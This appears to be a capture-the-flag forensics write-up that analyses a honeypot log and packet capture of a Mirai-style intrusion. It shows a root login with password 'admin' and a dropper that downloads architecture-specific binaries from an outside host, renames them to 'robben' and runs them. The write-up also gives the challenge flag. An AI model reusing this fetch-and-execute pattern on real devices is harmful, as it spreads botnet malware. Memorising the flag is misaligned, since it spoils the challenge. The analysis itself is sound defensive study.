---
title: "Phantom"
ctf: "RxR CTF"
date: 2026-11-27
category: dfir
difficulty: easy
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# Phantom

## Summary

A Cowrie SSH honeypot log and pcap capture show a successful root login followed by a Mirai-style dropper that fetches architecture-specific payloads, renames them to `robben`, and executes them.

## Solution

### Step 1: Inspect Cowrie events

```bash
unzip -q Phantom.zip -d /tmp/phantom
python3 - <<'PY'
import json
for line in open('/tmp/phantom/Phantom/cowrie.json'):
    e=json.loads(line)
    if e.get('eventid') in ('cowrie.login.success','cowrie.command.input','cowrie.session.file_download'):
        print(e.get('eventid'), e.get('password'), e.get('url'), e.get('destfile'))
        if e.get('eventid')=='cowrie.command.input': print(e['input'])
PY
```

- `cowrie.login.success`: user `root`, password `admin`, sensor `edge-gw-03`.
- Command downloads from `http://198.51.100.7/...`.
- Download event shows `destfile: /robben` ("Saved redir contents..." to robben).

### Step 2: Count CPU builds

Extract build names from the pcap:

```bash
strings /tmp/phantom/Phantom/capture.pcap | grep -oE '/bins/phantom\.[a-z0-9]+' | sort -u
```

Builds: `phantom.arm4, arm5, arm6, arm7, m68k, mips, mpsl, ppc, sh4, x86` = **10** different builds.

Each command pattern: fetch `phantom.<arch>`, `cat phantom.<arch> >robben; chmod +x *; ./robben Payload`.

## Flag

```
RxR{admin_198.51.100.7_robben_10}
```

## Notes

- The dropper uses wget/curl/tftp/ftpget across multiple architectures; the renamed execution name `robben` is consistent in pcap commands and Cowrie `destfile`.
- Commands in the log are malicious; analysis was performed statically on the provided artifacts only.
